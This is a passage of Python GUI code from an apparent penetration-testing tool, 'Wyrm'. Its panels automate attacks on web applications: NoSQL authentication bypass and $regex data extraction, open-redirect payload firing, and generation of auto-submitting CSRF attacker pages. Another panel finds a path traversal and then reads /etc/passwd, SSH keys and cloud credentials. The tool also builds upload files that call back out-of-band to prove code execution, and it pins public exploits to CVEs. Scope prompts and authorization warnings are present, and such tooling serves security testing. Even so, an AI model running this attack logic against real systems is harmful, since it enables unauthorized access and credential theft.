                cell = ("<span style='color:#da1e28'><b>changed → injectable</b></span>" if r["changed"]
                        else "<span style='color:#8d8d8d'>no change</span>")
            rows.append(f"<tr><td><code>{escape(r['label'])}</code></td><td>{st}</td><td>{cell}</td></tr>")
        rows.append("</table>")
        parts = [f"<p style='color:{colour}'><b>{escape(head)}</b></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['detail'])}</p>",
                 f"<p style='color:#8d8d8d'>Baseline status (original value): "
                 f"{escape(str(result['baseline']))}</p>", "".join(rows)]
        self.nq_out.setHtml("".join(parts))

    def _nosql_bypass(self):
        base, host = self._nosql_target()
        if not base:
            return
        body = self._nosql_body()
        if body is None:
            return
        if not self._nosql_guard(host):
            return
        user_field = self.nq_user.text().strip() or "username"
        pass_field = self.nq_pass.text().strip() or "password"
        username = json.loads(body).get(user_field) if user_field in nosql.parse_fields(body) else None
        username = username if isinstance(username, str) else None
        marker = self.nq_marker.text().strip() or None
        self.nq_out.setHtml("<p style='color:#8d8d8d'>Sending the authentication-bypass bodies…</p>")

        def work():
            baseline = self._nosql_send(base, body)   # the real (wrong) password = failing baseline
            rows, bypassed = [], False
            for b in nosql.authbypass_bodies(body, user_field, pass_field, username):
                try:
                    resp = self._nosql_send(base, b["body"])
                except Exception as e:  # noqa: BLE001
                    rows.append({"label": b["label"], "err": str(e)})
                    continue
                ok_in = nosql.is_true(baseline, resp, marker)
                bypassed = bypassed or ok_in
                rows.append({"label": b["label"], "note": b["note"], "ok": ok_in,
                             "status": resp["status"], "body": b["body"]})
            return {"rows": rows, "bypassed": bypassed, "baseline": baseline.get("status")}

        self.win.runner.run(work, self._nosql_bypass_show)

    def _nosql_bypass_show(self, ok, result):
        if not ok:
            self.nq_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Bypass probe failed: "
                                f"{escape(str(result))}</pre>")
            return
        v = nosql.verdict_bypass(result["bypassed"])
        colour = "#da1e28" if result["bypassed"] else "#8d8d8d"
        head = "⚠ Authentication bypass confirmed" if result["bypassed"] else "No authentication bypass"
        parts = [f"<p style='color:{colour}'><b>{escape(head)}</b></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['detail'])}</p>",
                 f"<p style='color:#8d8d8d'>Failing baseline status (real wrong password): "
                 f"{escape(str(result['baseline']))}</p>"]
        for r in result["rows"]:
            if r.get("err"):
                parts.append(f"<p style='color:#ff832b'><code>{escape(r['label'])}</code>: "
                             f"{escape(r['err'][:60])}</p>")
                continue
            tag = ("<span style='color:#da1e28'><b>logged in</b></span>" if r["ok"]
                   else "<span style='color:#8d8d8d'>rejected</span>")
            parts.append(f"<p><code>{escape(r['label'])}</code> → status {escape(str(r['status']))} {tag}<br>"
                         f"<span style='color:#8d8d8d'>{escape(r['note'])}</span></p>")
            if r["ok"]:
                parts.append(f"<pre style='white-space:pre-wrap'>{escape(r['body'])}</pre>")
        self.nq_out.setHtml("".join(parts))

    def _nosql_extract(self):
        base, host = self._nosql_target()
        if not base:
            return
        body = self._nosql_body()
        if body is None:
            return
        field = self.nq_field.currentText().strip()
        if not field:
            self.win.toast("Pick the field to extract.", 3000)
            return
        if not self._nosql_guard(host):
            return
        marker = self.nq_marker.text().strip() or None
        user_field = self.nq_user.text().strip() or "username"
        cs = nosql.charset(self.nq_charset.currentText())
        self.nq_out.setHtml(f"<p style='color:#8d8d8d'>Extracting <code>{escape(field)}</code> via $regex "
                            "(this sends many requests)…</p>")

        def work():
            # Pin the username to the captured account so the oracle is about this record's field.
            pinned = body
            uname = json.loads(body).get(user_field)
            if isinstance(uname, str):
                pinned = nosql.set_field(body, user_field, uname) or body
            baseline = self._nosql_send(base, pinned)   # original (field doesn't match) = failing baseline
            recovered, steps = "", 0
            max_len = 64
            while len(recovered) < max_len:
                found = None
                for s in nosql.extraction_step(pinned, field, recovered, cs):
                    steps += 1
                    try:
                        resp = self._nosql_send(base, s["body"])
                    except Exception as e:  # noqa: BLE001
                        return {"err": str(e), "recovered": recovered, "steps": steps}
                    if nosql.is_true(baseline, resp, marker):
                        found = s["char"]
                        break
                if found is None:
                    break   # no char matched -> end of string (or not extractable further)
                recovered += found
            return {"recovered": recovered, "steps": steps, "charset": self.nq_charset.currentText()}

        self.win.runner.run(work, self._nosql_extract_show)

    def _nosql_extract_show(self, ok, result):
        if not ok:
            self.nq_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Extraction failed: "
                                f"{escape(str(result))}</pre>")
            return
        if result.get("err"):
            self.nq_out.setHtml(f"<p style='color:#ff832b'>Stopped after {escape(str(result['steps']))} "
                                f"requests: {escape(result['err'][:80])}</p>"
                                f"<p>Recovered so far: <code>{escape(result.get('recovered',''))}</code></p>")
            return
        rec = result["recovered"]
        if rec:
            parts = [f"<p style='color:#da1e28'><b>⚠ Extracted value</b></p>",
                     f"<pre style='white-space:pre-wrap'>{escape(rec)}</pre>",
                     f"<p style='color:#8d8d8d'>{escape(str(len(rec)))} characters in "
                     f"{escape(str(result['steps']))} requests over the <b>{escape(result['charset'])}</b> "
                     "charset. The field's contents leaked through a $regex oracle — NoSQL injection with data "
                     "extraction.</p>"]
        else:
            parts = ["<p style='color:#8d8d8d'>Nothing extracted — no character matched the first position. "
                     "The $regex operator may be rejected (the field is cast to a string), the oracle (success "
                     "marker / status differential) may not fire, or the charset is too narrow. Confirm with "
                     "<b>Test operators</b> first.</p>"]
        self.nq_out.setHtml("".join(parts))

    # ---------------------------------------------------------------- Open redirect proof
    def _openredir(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>Open-redirect proof.</b> Turn a <i>suspected</i> unvalidated redirect into a reproducible PoC. "
            "Wyrm fires a set of <b>bypass payloads</b> (<code>//canary</code>, <code>/\\canary</code>, "
            "<code>https:/canary</code>, <code>target@canary</code>, …) that each carry a unique <b>canary host</b>, "
            "follows the response without redirecting, and decides — the browser's own way — where each would send a "
            "victim. A destination of the canary host is a confirmed open redirect. In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        trow = QHBoxLayout()
        trow.addWidget(QLabel("Target"))
        self.orr_url = mono(QLineEdit())
        self.orr_url.setPlaceholderText("https://app.target/login?next=FUZZ")
        trow.addWidget(self.orr_url, 1)
        v.addLayout(trow)

        prow = QHBoxLayout()
        prow.addWidget(QLabel("Redirect param"))
        self.orr_param = QComboBox()
        self.orr_param.setEditable(True)
        self.orr_param.addItems(list(openredirect.REDIRECT_PARAMS))
        self.orr_param.setToolTip("The query parameter that carries the redirect target (editable)")
        prow.addWidget(self.orr_param)
        prow.addWidget(QLabel("Watch"))
        self.orr_follow = QCheckBox("also check meta/JS body sinks")
        self.orr_follow.setChecked(True)
        prow.addWidget(self.orr_follow)
        prow.addStretch(1)
        v.addLayout(prow)

        brow = QHBoxLayout()
        rb = QPushButton("Test open redirect")
        rb.setObjectName("Primary")
        rb.setToolTip("Fire every bypass payload at the parameter and classify where each response would navigate")
        rb.clicked.connect(self._orr_run)
        brow.addWidget(rb)
        brow.addStretch(1)
        v.addLayout(brow)

        self.orr_out = QTextBrowser()
        self.orr_out.setOpenLinks(False)
        v.addWidget(self.orr_out, 1)
        return w

    def _orr_run(self):
        raw = self.orr_url.text().strip()
        if not raw:
            self.win.toast("Enter a target URL first.", 3000)
            return
        base = raw if "://" in raw else "https://" + raw
        sp = urlparse(base)
        host = sp.hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return
        if not self._orr_guard(host):
            return
        param = (self.orr_param.currentText() or "next").strip()
        token = secrets.token_hex(4)
        canary = openredirect.canary_host(token)
        probes = openredirect.payloads(canary, host)
        check_body = self.orr_follow.isChecked()
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        self.orr_out.setHtml(f"<p style='color:#8d8d8d'>Testing <b>{escape(param)}</b> with "
                             f"{len(probes)} payloads (canary <code>{escape(canary)}</code>)…</p>")

        def work():
            from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

            import requests
            out = []
            for pr in probes:
                s = urlsplit(base)
                q = dict(parse_qsl(s.query, keep_blank_values=True))
                q[param] = pr["payload"]
                target = urlunsplit((s.scheme, s.netloc, s.path, urlencode(q), s.fragment))
                row = {"technique": pr["technique"], "payload": pr["payload"]}
                try:
                    resp = requests.get(target, timeout=15.0, proxies=px, verify=vf, allow_redirects=False)
                except Exception as e:  # noqa: BLE001
                    row["err"] = str(e)
                    out.append(row)
                    continue
                body = resp.text if check_body else ""
                sink = openredirect.find_sink(resp.status_code, dict(resp.headers), body, base, canary)
                loc = resp.headers.get("Location", "")
                cls = openredirect.classify(loc, base, canary) if loc else {"dest": "", "offsite": False}
                row.update({"status": resp.status_code, "location": loc, "sink": sink,
                            "dest": (sink or cls).get("dest", ""), "offsite": cls.get("offsite", False)})
                out.append(row)
            return {"rows": out, "param": param, "canary": canary}

        self.win.runner.run(work, self._orr_show)

    def _orr_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Test an out-of-scope host for open redirect?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Only test systems you are authorized to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _orr_show(self, ok, result):
        if not ok:
            self.orr_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Test failed: "
                                 f"{escape(str(result))}</pre>")
            return
        rows = result["rows"]
        confirmed = [r for r in rows if r.get("sink")]
        offsite = any(r.get("offsite") for r in rows)
        v = openredirect.verdict(bool(confirmed), offsite)
        head = ("#da1e28", "⚠ Open redirect confirmed") if confirmed else ("#8d8d8d", "No open redirect confirmed")
        parts = [f"<p style='color:{head[0]}'><b>{head[1]}</b></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['detail'])}</p>"]
        if confirmed:
            parts.append(f"<p style='color:#8d8d8d'>{escape(openredirect.chaining_note(result['param']))}</p>")
        table = ["<table cellpadding=4 style='border-collapse:collapse'>",
                 "<tr style='color:#8d8d8d'><th align=left>Technique</th><th align=left>Payload</th>"
                 "<th align=left>Status</th><th align=left>Result</th></tr>"]
        for r in rows:
            if r.get("err"):
                res = f"<span style='color:#ff832b'>error: {escape(r['err'][:50])}</span>"
                st = "—"
            elif r.get("sink"):
                res = (f"<span style='color:#da1e28'><b>→ {escape(r['dest'])}</b> "
                       f"({escape(r['sink']['sink'])})</span>")
                st = escape(str(r.get("status", "")))
            elif r.get("offsite"):
                res = f"<span style='color:#ff832b'>off-site → {escape(r.get('dest', ''))}</span>"
                st = escape(str(r.get("status", "")))
            else:
                res = "<span style='color:#8d8d8d'>stayed on host</span>"
                st = escape(str(r.get("status", "")))
            table.append(f"<tr><td>{escape(r['technique'])}</td><td><code>{escape(r['payload'])}</code></td>"
                         f"<td>{st}</td><td>{res}</td></tr>")
        table.append("</table>")
        parts.append("".join(table))
        self.orr_out.setHtml("".join(parts))

    # ---------------------------------------------------------------- CSRF confirmation → PoC
    _CSRF_COLOURS = {"high": "#da1e28", "medium": "#ff832b", "low": "#f1c21b", "info": "#8d8d8d"}

    def _csrf(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>CSRF confirmation.</b> Turn a <i>suspected</i> cross-site request forgery into a reproducible "
            "one-click PoC. Paste the captured state-changing request; Wyrm weighs every defense that would stop "
            "a cross-origin forgery (anti-CSRF token, a guard header a form can't set, a content-type no form can "
            "produce, a <code>SameSite</code> cookie) and — when nothing blocks it — builds the exact attacker "
            "page: an <b>auto-submitting HTML form</b>, or a credentialed <code>fetch</code> for JSON endpoints. "
            "Open it while logged in to the target to fire the action. Nothing is sent from here.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        mrow = QHBoxLayout()
        mrow.addWidget(QLabel("Method"))
        self.cf_method = QComboBox()
        self.cf_method.addItems(["POST", "PUT", "PATCH", "DELETE", "GET"])
        self.cf_method.setFixedWidth(90)
        mrow.addWidget(self.cf_method)
        mrow.addWidget(QLabel("Target"))
        self.cf_url = mono(QLineEdit())
        self.cf_url.setPlaceholderText("https://app.target/account/transfer")
        mrow.addWidget(self.cf_url, 1)
        v.addLayout(mrow)

        crow = QHBoxLayout()
        crow.addWidget(QLabel("Content-Type"))
        self.cf_ct = QComboBox()
        self.cf_ct.setEditable(True)
        self.cf_ct.addItems(["application/x-www-form-urlencoded", "application/json",
                             "multipart/form-data", "text/plain"])
        self.cf_ct.setMinimumWidth(240)
        crow.addWidget(self.cf_ct)
        crow.addWidget(QLabel("Session cookie"))
        self.cf_samesite = QComboBox()
        self.cf_samesite.addItems(["SameSite: unknown", "SameSite: None", "SameSite: Lax", "SameSite: Strict"])
        self.cf_samesite.setToolTip("The target session cookie's SameSite attribute, if you know it "
                                    "(Lax/Strict blocks a classic cross-site forgery)")
        crow.addWidget(self.cf_samesite)
        crow.addStretch(1)
        v.addLayout(crow)

        v.addWidget(QLabel("Request body"))
        self.cf_body = mono(QPlainTextEdit())
        self.cf_body.setPlaceholderText("amount=1000&to=attacker   —or—   {\"amount\": 1000, \"to\": \"attacker\"}")
        self.cf_body.setFixedHeight(70)
        v.addWidget(self.cf_body)

        v.addWidget(QLabel("Request headers (optional — paste to detect a guard header the forgery can't set)"))
        self.cf_headers = mono(QPlainTextEdit())
        self.cf_headers.setPlaceholderText("X-Requested-With: XMLHttpRequest\nX-CSRF-Token: …")
        self.cf_headers.setFixedHeight(50)
        v.addWidget(self.cf_headers)

        brow = QHBoxLayout()
        b = QPushButton("Assess && build PoC")
        b.setObjectName("Primary")
        b.setToolTip("Weigh the CSRF defenses and generate the attacker page")
        b.clicked.connect(self._csrf_run)
        brow.addWidget(b)
        self.cf_copy = QPushButton("Copy PoC")
        self.cf_copy.setToolTip("Copy the generated PoC HTML to the clipboard")
        self.cf_copy.clicked.connect(self._csrf_copy)
        self.cf_copy.setEnabled(False)
        brow.addWidget(self.cf_copy)
        self.cf_save = QPushButton("Save PoC…")
        self.cf_save.setToolTip("Save the generated PoC as an .html file")
        self.cf_save.clicked.connect(self._csrf_save)
        self.cf_save.setEnabled(False)
        brow.addWidget(self.cf_save)
        self.cf_add = QPushButton("Add to findings")
        self.cf_add.setToolTip("Save a forgeable CSRF as a report finding, with the PoC as evidence")
        self.cf_add.clicked.connect(self._csrf_add_finding)
        self.cf_add.setEnabled(False)
        brow.addWidget(self.cf_add)
        brow.addStretch(1)
        v.addLayout(brow)

        self.cf_out = QTextBrowser()
        self.cf_out.setOpenLinks(False)
        v.addWidget(self.cf_out, 1)

        v.addWidget(QLabel("Proof-of-concept page"))
        self.cf_poc = mono(QPlainTextEdit())
        self.cf_poc.setReadOnly(True)
        self.cf_poc.setFixedHeight(150)
        self.cf_poc.setPlaceholderText("The generated CSRF PoC HTML appears here.")
        v.addWidget(self.cf_poc)
        self._cf_poc_html = ""
        self._cf_finding = None
        return w

    def _csrf_request(self) -> dict:
        samesite_map = {0: "", 1: "None", 2: "Lax", 3: "Strict"}
        headers = {}
        for line in self.cf_headers.toPlainText().splitlines():
            if ":" in line:
                k, _s, val = line.partition(":")
                if k.strip():
                    headers[k.strip()] = val.strip()
        return {
            "method": self.cf_method.currentText(),
            "url": self.cf_url.text().strip(),
            "content_type": self.cf_ct.currentText().strip(),
            "body": self.cf_body.toPlainText(),
            "headers": headers,
            "samesite": samesite_map.get(self.cf_samesite.currentIndex(), ""),
        }

    def _csrf_run(self):
        req = self._csrf_request()
        if not req["url"]:
            self.win.toast("Enter the target URL first.", 3000)
            return
        if "://" not in req["url"]:
            req["url"] = "https://" + req["url"]
            self.cf_url.setText(req["url"])

        v = csrf.verdict(req)
        a = v["assessment"]
        colour = self._CSRF_COLOURS.get(v["severity"], "#8d8d8d")
        mark = "⚠" if v["forgeable"] else "✓"
        parts = [f"<p style='color:{colour}'><b>{mark} {escape(v['label'])}</b> "
                 f"<span style='color:#8d8d8d'>({escape(v['severity'])})</span></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['reason'])}</p>"]
        if a["weaknesses"]:
            parts.append("<p style='color:#8d8d8d'><b>Why it's forgeable</b></p><ul style='color:#8d8d8d'>")
            parts += [f"<li>{escape(x)}</li>" for x in a["weaknesses"]]
            parts.append("</ul>")
        if a["protections"]:
            parts.append("<p style='color:#8d8d8d'><b>Defenses present</b></p><ul style='color:#24a148'>")
            parts += [f"<li>{escape(x)}</li>" for x in a["protections"]]
            parts.append("</ul>")
        self.cf_out.setHtml("".join(parts))

        poc = csrf.build_poc(req)
        self._cf_poc_html = poc["html"]
        self.cf_poc.setPlainText(poc["html"])
        self.cf_copy.setEnabled(True)
        self.cf_save.setEnabled(True)

        tech = "an auto-submitting HTML form" if poc["technique"] == "html-form" else "a credentialed fetch"
        if v["forgeable"]:
            self._cf_finding = {
                "title": f"CSRF: {req['method']} {urlparse(req['url']).path or '/'} forgeable cross-site",
                "severity": "high" if v["severity"] == "high" else "medium",
                "url": req["url"],
                "description": v["reason"] + f" PoC technique: {tech}.",
                "evidence": poc["html"],
            }
            self.cf_add.setEnabled(True)
        else:
            self._cf_finding = None
            self.cf_add.setEnabled(False)

    def _csrf_copy(self):
        if not self._cf_poc_html:
            return
        QGuiApplication.clipboard().setText(self._cf_poc_html)
        self.win.toast("PoC HTML copied to the clipboard.", 2500)

    def _csrf_save(self):
        if not self._cf_poc_html:
            return
        path, _ = QFileDialog.getSaveFileName(self, "Save CSRF PoC", "csrf-poc.html",
                                              "HTML files (*.html);;All files (*)")
        if not path:
            return
        try:
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(self._cf_poc_html)
        except OSError as e:
            self.win.toast(f"Could not save: {e}", 4000)
            return
        self.win.toast("PoC saved.", 2500)

    def _csrf_add_finding(self):
        f = getattr(self, "_cf_finding", None)
        if not f:
            return
        self.win.add_finding_dialog(title=f["title"], severity=f["severity"], url=f["url"],
                                    description=f["description"], evidence=f["evidence"])

    # ---------------------------------------------------------------- File read/write → RCE chaining
    def _filechain(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>File → RCE chaining.</b> Turn a file-read or file-write primitive into a concrete RCE path. "
            "<b>Read chain:</b> Wyrm finds a working path-traversal (reading <code>/etc/passwd</code>), then reads a "
            "curated set of <b>RCE-enabling files</b> through it (SSH keys, framework secrets, cloud creds) and lists "
            "the escalation each leak unlocks — confirmed by content, never a guess. <b>Write proof:</b> build a "
            "<b>benign</b> file whose only action is an OOB callback, to prove an upload directory executes code. "
            "In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        # --- Read chain ---
        v.addWidget(QLabel("<b>Read chain</b> — a file-read sink (a parameter whose value is a file path)"))
        rrow = QHBoxLayout()
        rrow.addWidget(QLabel("Target"))
        self.fc_url = mono(QLineEdit())
        self.fc_url.setPlaceholderText("https://app.target/download?file=report.pdf")
        rrow.addWidget(self.fc_url, 1)
        rrow.addWidget(QLabel("Param"))
        self.fc_param = mono(QLineEdit())
        self.fc_param.setPlaceholderText("file")
        self.fc_param.setFixedWidth(110)
        rrow.addWidget(self.fc_param)
        rrow.addWidget(QLabel("Depth"))
        self.fc_depth = QSpinBox()
        self.fc_depth.setRange(1, 12)
        self.fc_depth.setValue(8)
        rrow.addWidget(self.fc_depth)
        v.addLayout(rrow)
        brow = QHBoxLayout()
        sb = QPushButton("Scan RCE-enabling files")
        sb.setToolTip("Find a working traversal, then read the curated RCE-enabling files through it")
        sb.clicked.connect(self._filechain_scan)
        brow.addWidget(sb)
        brow.addStretch(1)
        v.addLayout(brow)

        # --- Write proof ---
        v.addWidget(QLabel("<b>Write proof</b> — a benign OOB-callback file for an arbitrary-write / upload sink"))
        wrow = QHBoxLayout()
        wrow.addWidget(QLabel("Language"))
        self.fc_lang = QComboBox()
        self.fc_lang.addItems(list(filechain.WRITE_PROOFS.keys()))
        wrow.addWidget(self.fc_lang)
        wb = QPushButton("Build proof file")
        wb.setToolTip("Arm an OOB token and build a benign callback file to upload")
        wb.clicked.connect(self._filechain_build_write)
        wrow.addWidget(wb)
        ww = QPushButton("Watch OOB")
        ww.setToolTip("After you upload and trigger the file, watch the OOB listener for the callback")
        ww.clicked.connect(self._filechain_watch_write)
        wrow.addWidget(ww)
        wrow.addStretch(1)
        v.addLayout(wrow)

        self.fc_out = QTextBrowser()
        self.fc_out.setOpenLinks(False)
        v.addWidget(self.fc_out, 1)
        return w

    def _filechain_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Run a file-read RCE chain on an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "This reads server files through a traversal primitive. Only test systems you are authorized to "
                "test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _filechain_scan(self):
        raw = self.fc_url.text().strip()
        param = self.fc_param.text().strip()
        if not raw or not param:
            self.win.toast("Enter the target URL and the file parameter name.", 3500)
            return
        u = urlparse(raw if "://" in raw else "https://" + raw)
        host = u.hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return
        if not self._filechain_guard(host):
            return
        base = raw if "://" in raw else "https://" + raw
        depth = int(self.fc_depth.value())
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        self.fc_out.setHtml("<p style='color:#8d8d8d'>Looking for a working traversal, then reading the "
                            "RCE-enabling files…</p>")

        def send(cand):
            from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

            import requests
            sp = urlsplit(base)
            q = dict(parse_qsl(sp.query))
            q[param] = cand
            url = urlunsplit((sp.scheme, sp.netloc, sp.path, urlencode(q), sp.fragment))
            try:
                r = requests.get(url, timeout=12.0, proxies=px, verify=vf, allow_redirects=False)
                return r.text or ""
            except Exception:  # noqa: BLE001 - unreachable candidate: treat as empty
                return ""

        def work():
            # phase 1 — find the traversal style+depth that reads /etc/passwd
            style_hit, depth_hit = None, None
            for st in filechain.TRAVERSAL_STYLES:
                for d in range(1, depth + 1):
                    if filechain.reads_passwd(send(filechain.build_candidate(st, d, "etc/passwd"))):
                        style_hit, depth_hit = st, d
                        break
                if style_hit:
                    break
            if not style_hit:
                return {"primitive": False, "leaked": []}
            # phase 2 — read each RCE-enabling file via the working traversal
            leaked = []
            for t in filechain.RCE_READ_TARGETS:
                text = send(filechain.build_candidate(style_hit, depth_hit, t["path"]))
                if filechain.read_confirmed(text, t):
                    leaked.append(t["key"])
            return {"primitive": True, "style": style_hit, "depth": depth_hit, "leaked": leaked}

        self.win.runner.run(work, self._filechain_scan_show)

    def _filechain_scan_show(self, ok, result):
        if not ok:
            self.fc_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Scan failed: "
                                f"{escape(str(result))}</pre>")
            return
        if not result.get("primitive"):
            self.fc_out.setHtml("<p style='color:#24a148'>No working path-traversal found on that parameter "
                                "(couldn't read <code>/etc/passwd</code>). The sink may be safe, or need a "
                                "different parameter / deeper traversal.</p>")
            return
        leaked = result["leaked"]
        leads = filechain.rce_leads(leaked)
        prim = f"<code>{escape(filechain.build_candidate(result['style'], result['depth'], 'etc/passwd'))}</code>"
        if leads:
            parts = [f"<p style='color:#da1e28'><b>⚠ Arbitrary read confirmed → {len(leads)} RCE lead(s)</b></p>",
                     f"<p style='color:#8d8d8d'>Working traversal: {prim}</p><ul>"]
            for lead in leads:
                parts.append(f"<li style='color:#da1e28'>{escape(lead)}</li>")
            parts.append("</ul>")
        else:
            parts = [f"<p style='color:#ff832b'><b>Arbitrary read confirmed</b> (traversal: {prim})</p>",
                     "<p style='color:#8d8d8d'>None of the curated RCE-enabling files were readable — the read "
                     "primitive is real but didn't reach a secret that chains to RCE. Try a deeper traversal or "
                     "app-specific config paths.</p>"]
        parts.append("<p style='color:#8d8d8d'>Read-only: Wyrm fetched these files, it changed nothing. Confirm a "
                     "leaked secret before reporting the chain.</p>")
        self.fc_out.setHtml("".join(parts))

    def _filechain_build_write(self):
        oobp = getattr(getattr(self.win, "security", None), "oob", None)
        if oobp is None or not oobp.oob_active():
            self.fc_out.setHtml("<p style='color:#ff832b'>Start the <b>OOB Interactions</b> listener first "
                                "(OOB Interactions tab → Start) — the write proof needs a callback URL.</p>")
            return
        token = secrets.token_hex(5)
        url = oobp.oob_payload(token)
        if not url:
            self.fc_out.setHtml("<p style='color:#ff832b'>OOB listener isn't ready — open OOB Interactions and "
                                "Start it.</p>")
            return
        self._fc_token = token
        p = filechain.write_proof(self.fc_lang.currentText(), url)
        self.fc_out.setHtml(
            f"<p><b>Upload this file:</b> <code>{escape(p['filename'])}</code></p>"
            f"<pre style='white-space:pre-wrap'>{escape(p['content'])}</pre>"
            f"<p style='color:#8d8d8d'>{escape(p['note'])}<br>Callback token: <code>{escape(token)}</code></p>"
            "<p style='color:#8d8d8d'>Upload it via the write/upload primitive, request it in the browser, then "
            "click <b>Watch OOB</b>.</p>")

    def _filechain_watch_write(self):
        token = getattr(self, "_fc_token", None)
        oobp = getattr(getattr(self.win, "security", None), "oob", None)
        if not token or oobp is None or not oobp.oob_active():
            self.fc_out.setHtml("<p style='color:#ff832b'>Build the proof file first (it arms the OOB token), and "
                                "keep the OOB listener running.</p>")
            return
        timeout = 25.0
        self.fc_out.append("<p style='color:#8d8d8d'>Watching the OOB listener for the callback…</p>")

        def work():
            import time as _t
            waited = 0.0
            while waited < timeout:
                if oobp.oob_hit(token):
                    return True
                _t.sleep(0.5)
                waited += 0.5
            return False

        def done(ok, hit):
            if not ok:
                self.fc_out.append(f"<pre style='color:#da1e28'>Watch failed: {escape(str(hit))}</pre>")
                return
            vd = filechain.verdict(bool(hit))
            colour = "#da1e28" if vd["confirmed"] else "#8d8d8d"
            head = "⚠ RCE confirmed — the uploaded file executed" if vd["confirmed"] else "No callback yet"
            self.fc_out.append(f"<p style='color:{colour}'><b>{escape(head)}</b><br>{escape(vd['detail'])}</p>")

        self.win.runner.run(work, done)

    # ---------------------------------------------------------------- Known-CVE → pinned public exploit
    def _cveexp(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>CVE → pinned public exploit.</b> Enter a CVE and Wyrm ranks it by real-world risk (CISA KEV → EPSS "
            "→ CVSS) and pins the <b>concrete</b> public exploits — vetted Exploit-DB references first, then the "
            "most-starred GitHub PoC repos — with an exploit-<b>maturity</b> label. This looks up public catalogues "
            "only; it sends nothing to any target and never runs the exploit. <b>Review external exploit code before "
            "you run it, and only against authorized targets.</b>")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        row = QHBoxLayout()
        row.addWidget(QLabel("CVE"))
        self.cx_id = mono(QLineEdit())
        self.cx_id.setPlaceholderText("CVE-2021-44228")
        self.cx_id.returnPressed.connect(self._cveexp_run)
        row.addWidget(self.cx_id, 1)
        b = QPushButton("Find exploits")
        b.clicked.connect(self._cveexp_run)
        row.addWidget(b)
        v.addLayout(row)

        self.cx_out = QTextBrowser()
        self.cx_out.setOpenExternalLinks(True)
        v.addWidget(self.cx_out, 1)
        return w

    def _cveexp_run(self):
        cve = self.cx_id.text().strip().upper()
        if not exploitmatch.is_cve(cve):
            self.win.toast("Enter a CVE id, e.g. CVE-2021-44228.", 3000)
            return
        self.cx_out.setHtml("<p style='color:#8d8d8d'>Checking CISA KEV, EPSS and public exploit sources…</p>")

        def work():
            import requests
            res = secsearch.search(cve)
            cve_obj = next((c for c in res.get("cves", []) if str(c.get("id", "")).upper() == cve), {})
            exploit_refs = cve_obj.get("exploit_refs") or []
            pocs = []
            try:
                r = requests.get(exploitmatch.poc_url(cve), headers={"User-Agent": "Wyrm"}, timeout=12)
                if r.status_code == 200:
                    pocs = r.json()
            except Exception:  # noqa: BLE001 - no PoC index for this CVE is fine
                pocs = []
            level, label = exploitmatch.maturity(bool(cve_obj.get("kev")), exploitmatch.parse_pocs(pocs), exploit_refs)
            return {"cve": cve, "obj": cve_obj, "level": level, "label": label,
                    "pinned": exploitmatch.pin(pocs, exploit_refs), "errors": res.get("errors", [])}

        self.win.runner.run(work, self._cveexp_show)

    _CX_COLOURS = {"weaponized": "#da1e28", "public-exploit": "#ff832b", "poc": "#f0b429", "none": "#24a148"}

    def _cveexp_show(self, ok, result):
        if not ok:
            self.cx_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Lookup failed: "
                                f"{escape(str(result))}</pre>")
            return
        obj = result["obj"]
        colour = self._CX_COLOURS.get(result["level"], "#8d8d8d")
        parts = [f"<h3 style='margin-bottom:2px'>{escape(result['cve'])}</h3>",
                 f"<p style='color:{colour}'><b>{escape(result['level'].replace('-', ' ').title())}</b> — "
                 f"{escape(result['label'])}</p>"]
        if obj:
            kev = obj.get("kev") or {}
            epss = obj.get("epss")
            bits = []
            if obj.get("score"):
                bits.append(f"CVSS {obj['score']} {escape(obj.get('severity', '') or '')}")
            if isinstance(epss, (int, float)):
                bits.append(f"EPSS {round(epss * 100)}% (30-day)")
            if kev:
                bits.append("on CISA KEV")
            if bits:
                parts.append(f"<p style='color:#8d8d8d'>{' · '.join(escape(b) for b in bits)}</p>")
            if obj.get("summary"):
                parts.append(f"<p>{escape(obj['summary'][:400])}</p>")
        else:
